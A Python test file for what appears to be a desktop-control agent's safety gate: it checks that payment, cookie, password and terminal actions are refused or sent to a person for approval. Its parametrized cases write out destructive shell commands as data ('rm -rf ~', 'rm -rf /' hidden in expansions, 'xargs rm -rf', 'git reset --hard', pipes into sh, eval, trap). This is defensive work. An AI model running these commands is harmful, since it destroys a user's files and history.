    """N16: only the last grab and the last frame sent keep decoded pixels; the ring keeps the PNG and what it needs
    to describe the frame. Measured: 8 different frames of 640x400 kept in the ring hold about two decoded frames,
    not eight."""
    import gc
    import tracemalloc
    w, h = 640, 400
    frames = [frame_of(picture(w, h, boxes=[(i * 40, i * 20, 40, 20, (0, 0, 0))])) for i in range(12)]
    fake = FakeBackend(w, h)
    c5, _ = capturer(fake, ring=8, quiet_ms=0)
    decoded = w * h * 3 * 2                                  # one frame's pixels and its filtered rows
    gc.collect()
    tracemalloc.start()
    try:
        for f in frames:
            fake.frame = f
            assert c5.frame().changed
        gc.collect()
        held, _ = tracemalloc.get_traced_memory()
    finally:
        tracemalloc.stop()
    assert len(c5.ring) == 8 and all(s.source.decoded is None and not s.source.thumb for s in c5.ring.latest(8))
    assert held < 3 * decoded, held                          # before N16: about 8 decoded frames
    assert c5.sent.source.decoded is not None                # the frame sent can still be inspected
    old = c5.ring.latest(8)[0]
    with pytest.raises(cap.Refused, match="no longer kept"):
        c5.inspect(c.Rect(0, 0, 10, 10, "pixels"), old)


def test_bands_of_another_width_are_never_reused():
    """N23: a thumbnail band is taken from the frame before only when its width is the same."""
    a = picture(320, 200)
    b = cap.Image(320, 200, 3, a.rows)
    assert a.grid() == (96, 60)
    old = a.bands((40, 60))                                   # as many bands, each of another width
    assert b.bands(None, a, old) == b.bands()


def test_only_the_bands_that_changed_are_summed_again():
    a = picture(320, 200)
    b_rows = list(a.rows)
    b_rows[150] = bytes([0]) * len(a.rows[150])
    b = cap.Image(320, 200, 3, tuple(b_rows))
    old = a.bands()
    new = b.bands(None, a, old)
    changed = [j for j, (x, y) in enumerate(zip(old, new)) if x is not y]
    assert len(changed) == 1 and new == b.bands() and b.thumbnail() == tuple(v for band in new for v in band)


# -- the element table end to end on a scaled frame (C5 + the gate + the executor)
def test_a_scaled_frame_keeps_the_element_table_in_the_backends_pixels_end_to_end():
    cont = Element(1, "push button", "Continue", rect=(200, 200, 200, 100))
    pw = Element(2, "password text", "Password", rect=(800, 400, 300, 60), password=True)
    fake = FakeBackend(1280, 800, elements=[cont, pw])
    fake.frame = frame_of(picture(1280, 800))
    c5, _ = capturer(fake, max_width=640)
    shot = c5.frame()
    assert (shot.width, shot.height) == (640, 400)
    listing = dict((e.id, r) for e, r in shot.listing(list(fake.table.values())))
    cx, cy = (listing[1][0] + listing[1][2] // 2, listing[1][1] + listing[1][3] // 2)
    px, py = (listing[2][0] + listing[2][2] // 2, listing[2][1] + listing[2][3] // 2)
    t = c.parse(f"press #1\nclick {cx} {cy}\nclick {px} {py}", coords="pixels", size=(shot.width, shot.height),
                elements={e.id: e for e in fake.table.values()})
    assert t.ok
    d = Driver(fake, ApprovalPolicy("auto"), sleep=lambda s: None).run(t.runnable, shot)
    assert [r.status for r in d.turn.lines] == ["done", "done", "refused"]
    assert fake.acted == [("press", 1, None)]
    moves = [e for e in fake.posted if isinstance(e, ev.MouseMove)]
    assert moves and 200 <= moves[0].x < 400 and 200 <= moves[0].y < 300            # inside Continue on screen
    assert d.rulings[2].verdict.rule == "password"


# ================================================================ C3/C5: the third review's findings (R1–R11, 2026-12-25)
def _pointer_at_each_up(f: FakeBackend) -> list[tuple[float, float] | None]:
    """Where the pointer was each time a button went up (from what the fake was sent)."""
    at, out = None, []
    for e in f.posted:
        if isinstance(e, ev.MouseMove):
            at = (e.x, e.y)
        elif isinstance(e, ev.MouseUp):
            out.append(at)
    return out


def _inside(e: Element, pos) -> bool:
    return pos is not None and g._contains(e.rect, *pos)


OK = el(31, "push button", "OK", (400, 400, 80, 30))


@pytest.mark.parametrize("pay_id", [OK.id, 32])
def test_a_refused_release_is_never_delivered_on_top_of_the_target(pay_id):
    """R1: the button went down on an ordinary control, which then became "Pay now"; the person refused the release.
    Letting go must not put the button up on Pay now: it moves off it to a spot where nothing can be pressed."""
    pay = dataclasses.replace(PAY, id=pay_id, rect=OK.rect)
    f = fake(OK, MESSAGE).then("post", lambda x: (x.drop(OK.id), x.put(pay)), after=1)
    d = drive(f"move {centre(OK)}\nhold mouse\nrelease mouse", f, mode="ask")
    assert d.statuses == ["done", "done", "refused"] and d.rules[-1] == "payment-identity" and d.asked
    ups = _pointer_at_each_up(f)
    assert ups and not any(_inside(pay, p) for p in ups), ups
    assert all(g.Situation(tuple(f.table.values()), f.frame.mapping).at_screen(p) == [] for p in ups)


def test_a_refused_release_on_the_control_it_went_down_on_is_not_delivered_there_either():
    """R1: hold on Send (approved), then the release on Send is declined: the button goes up off Send."""
    answers = iter([True, False])
    f = fake(SEND, MESSAGE)
    t = c.parse(f"move {centre(SEND)}\nhold mouse\nrelease mouse", coords="pixels", size=(W, H),
                elements=table(SEND, MESSAGE))
    r = Driver(f, ApprovalPolicy("ask"), ask_human=lambda s: next(answers), sleep=lambda s: None).run(
        t.runnable, f.frame.mapping)
    assert [x.status for x in r.turn.lines] == ["done", "done", "refused"]
    ups = _pointer_at_each_up(f)
    assert ups and not any(_inside(SEND, p) for p in ups)


def test_replay_refusal_cancels_the_hold_off_the_original_control():
    f = fake(NEXT, SEND)
    t = c.parse(f"move {centre(NEXT)}\nhold mouse\nrelease mouse", coords="pixels", size=(W, H),
                elements=table(NEXT, SEND))
    r = Driver(f, ApprovalPolicy("auto"), sleep=lambda s: None).run(
        t.runnable, f.frame.mapping,
        expect=lambda cmd, situation: "replay mismatch" if isinstance(cmd, c.ReleaseMouse) else None)
    assert [x.status for x in r.turn.lines] == ["done", "done", "refused"]
    ups = _pointer_at_each_up(f)
    assert len(ups) == 1 and not _inside(NEXT, ups[0])


def test_cleanup_warns_when_a_changed_control_covers_every_release_point():
    f = fake(NEXT)
    t = c.parse(f"move {centre(NEXT)}\nhold mouse\nrelease mouse", coords="pixels", size=(W, H),
                elements=table(NEXT))

    def changed(cmd, situation):
        if isinstance(cmd, c.ReleaseMouse):
            f.put(dataclasses.replace(NEXT, rect=(0, 0, W, H)))
            return "screen changed"

    r = Driver(f, ApprovalPolicy("auto"), sleep=lambda s: None).run(t.runnable, f.frame.mapping, expect=changed)
    assert not r.ok and "may have activated" in r.text()
    assert len(_pointer_at_each_up(f)) == 1


def test_cleanup_warns_when_the_original_point_is_now_outside_the_window():
    f = fake(NEXT)
    t = c.parse(f"move {centre(NEXT)}\nhold mouse\nrelease mouse", coords="pixels", size=(W, H),
                elements=table(NEXT))

    def moved(cmd, situation):
        if isinstance(cmd, c.ReleaseMouse):
            f.drop(NEXT.id)
            f.pointer_allowed = lambda x, y: False
            return "window moved"

    r = Driver(f, ApprovalPolicy("auto"), sleep=lambda s: None).run(t.runnable, f.frame.mapping, expect=moved)
    assert not r.ok and "may have activated" in r.text()


def test_an_unrefused_hold_still_lets_go_where_it_went_down():
    """R1: with nothing refused and the control unchanged, letting go at the end of the turn moves back to where the
    button went down, as before."""
    f = fake(NEXT, SEND)
    drive(f"move {centre(NEXT)}\nhold mouse\nmove {centre(SEND)}", f)
    ups = _pointer_at_each_up(f)
    assert len(ups) == 1 and _inside(NEXT, ups[0])


def test_a_split_hold_is_refused_when_there_is_nowhere_to_let_go_without_pressing_something():
    """R1: a hold is offered only when it can be cancelled: a spot where nothing can be pressed must be on screen."""
    wall = el(40, "push button", "Big", (0, 0, W, H))
    f = fake(wall)
    d = drive("move 10 10\nhold mouse", f)
    assert d.statuses == ["done", "refused"] and "let go" in d.result.turn.lines[-1].detail
    assert not any(isinstance(e, ev.MouseDown) for e in f.posted)


def _titles(*facts: g.Facts):
    """Facts read one after another (the last one stays)."""
    seq = list(facts)
    return lambda: seq.pop(0) if len(seq) > 1 else seq[0]


def test_a_window_title_change_keeps_the_terminals_pending_command():
    """R2: the terminal's title changes between the typing and the Return (a shell sets it as it runs): the typed
    line is kept by the app's own name, so the destructive command still asks."""
    facts = _titles(g.Facts(app="ada@box: ~/src", surface="xterm"), g.Facts(app="git reset --hard", surface="xterm"))
    d = drive('type "git reset --hard"\npress enter', term_fake(), mode="ask", facts=facts)
    assert d.rules == [g.ALLOWED, "destructive-command"] and d.asked and d.statuses == ["done", "refused"]


@pytest.mark.parametrize("second", [g.Facts(app="t"), g.Facts(app="t", surface="xterm")])
def test_a_missing_or_newly_known_app_name_makes_the_terminal_line_unknown(second):
    """R2: one read of the windows that failed (no app name where there was one, or the other way round) never
    gives a fresh, fully known line."""
    first = g.Facts(app="t", surface="xterm") if second.surface is None else g.Facts(app="t")
    d = drive('type "echo hi"\npress enter', term_fake(), mode="ask", facts=_titles(first, second))
    assert d.rules == [g.ALLOWED, "unchecked-command"] and d.asked


def test_a_terminal_line_typed_through_another_element_is_unknown():
    """R2: the same app, another element: the line is not the one that was tracked."""
    f = term_fake()
    f.then("post", lambda x: (x.drop(TERM.id), x.put(dataclasses.replace(TERM, id=18))))
    d = drive('type "echo hi"\npress enter', f, mode="ask", facts=lambda: g.Facts(surface="xterm"))
    assert d.rules == [g.ALLOWED, "unchecked-command"] and d.asked


def test_two_terminal_apps_keep_lines_of_their_own():
    gate = g.Gate()
    a = situation(TERM, surface="xterm")
    b = situation(TERM, surface="kitty")
    [cmd] = turn('type "git reset --hard"', TERM)
    gate.ran(cmd, a)
    [enter] = turn("press enter", TERM)
    assert gate.judge(enter, situation(TERM, surface="xterm")).rule == "destructive-command"
    assert gate.judge(enter, b).outcome == g.ALLOWED


@pytest.mark.parametrize("text", ["rm -rf ${HOME}", "rm -rf ${HOME}/", 'rm -r "${HOME}"', "rm -rf ${HOME}/*",
                                  "cd /tmp && rm -rf ${HOME}", "echo ${x:-$(rm -rf /)}", "${ rm -rf /; }"])
def test_a_braced_home_folder_is_still_a_hard_refusal(text):
    """R3: a parameter expansion's braces are part of its word, never a command's end."""
    assert g.shell_danger(text) is not None and g.shell_danger(text).name == "rm-root", text


def test_the_splitter_keeps_a_parameter_expansion_whole_and_reads_what_is_inside():
    assert g.commands_in("rm -rf ${HOME}; ls") == ["rm -rf ${HOME}", " ls"]
    assert "rm -rf /" in g.commands_in("echo ${x:-$(rm -rf /)}")
    assert g.commands_in("{ ls; }") == ["", " ls", " ", ""]


@pytest.mark.parametrize("run_it", ["press ctrl+o", 'hold ctrl\ntype "o"\nrelease ctrl'])
def test_after_ctrl_o_the_line_at_the_prompt_is_unknown(run_it):
    """R4: bash's operate-and-get-next runs the line and loads the next history entry: the Return after it asks."""
    answers = iter([True, True])
    f = term_fake()
    t = c.parse(f'type "echo a"\n{run_it}\npress enter', coords="pixels", size=(W, H), elements=table(TERM))
    asked: list[str] = []
    r = Driver(f, ApprovalPolicy("ask"), sleep=lambda s: None,
               ask_human=lambda s: asked.append(s) or next(answers, False)).run(t.runnable, f.frame.mapping)
    rules = [x.verdict.rule for x in r.rulings]
    assert rules[-1] == "unchecked-command" and asked and asked[-1].startswith("press enter"), rules


def test_ctrl_o_outside_a_shell_place_leaves_the_typed_line_alone():
    gate = g.Gate()
    s = situation(MESSAGE)
    [cmd] = turn("press ctrl+o", MESSAGE)
    assert not gate.line(cmd, s).gets_next()


def test_release_all_with_the_middle_button_held_on_a_terminal_pastes():
    """R5: `release all` lets the middle button go where the pointer is: the terminal's line is unknown after it."""
    f = term_fake()
    d = drive(f"move 10 700\nhold mouse middle\nmove {centre(TERM)}\nrelease all\npress enter", f, mode="ask")
    assert d.rules[-1] == "unchecked-command" and d.asked, d.rules


@pytest.mark.parametrize("text", ["git --git-dir x reset --hard", "git --work-tree w reset --hard",
                                  "git -C d --namespace n push --force", "git --git-dir=x reset --hard"])
def test_git_s_own_options_with_a_value_never_hide_the_subcommand(text):
    """R6: `--git-dir X` is one option and its value, so the subcommand after it is read."""
    assert g.destructive(text) is not None and g.destructive(text).name == "git-discard", text
    assert g.destructive("git --git-dir x status") is None


WRAPPED = ["ls | xargs rm -rf", "ls | xargs -n 1 rm -rf", "find . -name x | xargs -I{} rm -rf {}",
           "xargs -0 rm -r", "find . -exec rm -r {} +", r"find . -exec git reset --hard \;",
           "env FOO=1 rm -r src", "env -u X rm -r src", "nice -n 5 rm -r src", "nice -5 rm -r src",
           "timeout 5 rm -r src", "bash -c 'rm -rf src'", "eval rm -r src"]


@pytest.mark.parametrize("text", WRAPPED)
def test_a_command_run_through_a_wrapper_is_read(text):
    """R8: xargs, find -exec, env, nice, timeout, a shell's -c and eval are read through; operands from the input
    are unknown, so `xargs rm -rf` asks."""
    assert g.destructive(text) is not None, text


@pytest.mark.parametrize("mode", ["auto", "ask", "deny"])
def test_xargs_rm_rf_asks_on_a_persons_own_desktop_in_every_mode(mode):
    d = drive('type "ls | xargs rm -rf\\n"', term_fake(), mode=mode)
    assert d.rules == ["destructive-command"] and d.statuses == ["refused"]
    assert bool(d.asked) == (mode != "deny")


def test_sudo_in_front_of_rm_is_read_the_same_way_and_is_still_denied():
    assert g.destructive("sudo -u bob rm -r src").name == "rm-recursive"
    assert g.shell_danger("sudo -u bob rm -r src").name == "sudo"


@pytest.mark.parametrize("text", ["ls | xargs rm -f", "nice -n 5 ls", "xargs echo", "find . -exec cat {} +",
                                  "env FOO=1 make", "timeout 5 rm -rf build"])
def test_ordinary_commands_through_a_wrapper_still_run(text):
    assert g.destructive(text) is None, text


@pytest.mark.parametrize("dialog_rect", [(0, 0, W, H), (200, 200, 600, 400)])
def test_a_plain_panel_inside_a_cookie_dialog_does_not_hide_its_text(dialog_rect):
    """R7: the OK sits in an ordinary "Actions" panel inside the cookie dialog: the dialog's text still counts."""
    dialog = el(20, "dialog", "We use cookies to track you", dialog_rect)
    panel = el(21, "panel", "Actions", (550, 500, 200, 60))
    ok = el(22, "push button", "OK", (600, 510, 80, 30))
    assert one(f"click {centre(ok)}", dialog, panel, ok).rule == "cookie"
    plain = el(20, "dialog", "Save changes?", dialog_rect)
    assert one(f"click {centre(ok)}", plain, panel, ok).outcome == g.ALLOWED


@pytest.mark.parametrize("text", ["echo 'rm -rf ~'", 'echo "rm -rf ~"', "printf 'rm -rf /\\n'",
                                  "grep 'rm -rf /' notes.txt", "echo 'rm -rf ~' || true", "echo 'a;rm -rf ~'"])
def test_a_quoted_argument_that_is_only_shown_is_data(text):
    """R9: a command that only shows its arguments, printing to the screen: its quoted text is not a command."""
    assert g.shell_danger(text) is None, text


@pytest.mark.parametrize("text", ["echo 'rm -rf ~' | sh", "echo 'rm -rf ~' |& bash", "echo 'rm -rf ~' >> ~/.bashrc",
                                  "$(echo 'rm -rf ~')", "`echo 'rm -rf ~'`", "x=$(echo 'rm -rf ~'); $x",
                                  "sh <(echo 'rm -rf ~')", "bash -c 'rm -rf ~'", "eval 'rm -rf ~'",
                                  "trap 'rm -rf ~' EXIT", "alias x='rm -rf ~'", "echo 'x'; rm -rf ~", "'rm' -rf ~",
                                  'echo "$(rm -rf ~)"', "echo $'rm -rf ~' | sh", "echo rm -rf ~ | sh"])
def test_quoted_text_that_runs_is_still_refused(text):
    """R9: executable substitutions, a shell's -c, eval, trap, alias, a pipe into a shell and a redirection keep
    their quoted text as commands."""
    assert g.shell_danger(text) is not None, text


def test_the_linear_substitution_check_reads_as_freefalls_pattern():
    """R10: the fetched-script check finds each substitution's end once, and answers as the full pattern does."""
    import random
    full = re.compile(g._REMOTE_SCRIPT, re.I | re.M)
    toks = ["sh", " ", "bash", "eval", "source", ".", "$(", "<(", "=(", "x=(", "`", ")", "curl", "wget", "x", ";", "|",
            "&", "\n", "'", '"', "python3", " -c ", "<<<", "-", "echo", "(", "]", "node", " -e ", "$", "sh -c "]
    rnd = random.Random(7)
    texts = [t[0] for t in TEXT_CASES] + ["".join(rnd.choice(toks) for _ in range(rnd.randint(1, 12)))
                                          for _ in range(20000)]
    wrong = [t for t in texts if bool(full.search(t)) != g._fetched_script(t)]
    assert not wrong, wrong[:10]


def _with_text(png: bytes, n: int) -> bytes:
    """The PNG with a tEXt chunk of its own after IHDR: the same pixels, other bytes."""
    import struct
    import zlib
    data = b"Comment\x00frame " + str(n).encode()
    chunk = struct.pack(">I", len(data)) + b"tEXt" + data + struct.pack(">I", zlib.crc32(b"tEXt" + data))
    return png[:33] + chunk + png[33:]


def test_a_blinking_cursor_settles_whatever_the_png_bytes_say():
    """R11: each frame carries another tEXt chunk; the two pixel states are compared decoded."""
    off_img, on_img = picture(1280, 800), picture(1280, 800, boxes=[(300, 200, 8, 16, (0, 0, 0))])
    frames = [Frame(_with_text(cap.encode(on_img if i % 2 == 0 else off_img), i), 1280, 800) for i in range(40)]
    fake = FakeBackend()
    fake.frame = frame_of(off_img)
    c5, clock = capturer(fake, poll_ms=100, quiet_ms=300, settle_ms=3000)
    c5.frame()
    fake.show(*frames)
    shot = c5.frame()
    assert shot.settled and clock.t < 1.5


def test_a_capture_region_that_moves_is_never_taken_for_a_blink():
    """R11: the same two pictures, but every other frame mapped elsewhere on the screen: not a blinking cursor."""
    off_img, on_img = picture(1280, 800), picture(1280, 800, boxes=[(300, 200, 8, 16, (0, 0, 0))])
    r1, r2 = (0.0, 0.0, 1280.0, 800.0), (1280.0, 0.0, 1280.0, 800.0)
    fake = FakeBackend()
    fake.frame = frame_of(off_img, region=r1)
    c5, clock = capturer(fake, poll_ms=100, quiet_ms=300, settle_ms=1000)
    c5.frame()
    fake.show(*([frame_of(on_img, region=r1), frame_of(off_img, region=r2)] * 20))
    assert not c5.frame().settled


def test_a_refusal_for_a_home_folders_child_says_so():
    """Improvement: `rm -rf ~/proj` stays refused in every mode, and the reason names an immediate child of the
    home directory; the whole home or the system keeps its own reason."""
    v = one('type "rm -rf ~/proj"', TERM)
    assert v.rule == "shell-danger" and "an immediate child of the home directory" in v.reason
    for text in ("rm -rf ~", "rm -rf /", "rm -rf ~/proj /etc"):
        v = one(f'type "{text}"', TERM)
        assert v.rule == "shell-danger" and "immediate child" not in v.reason, text
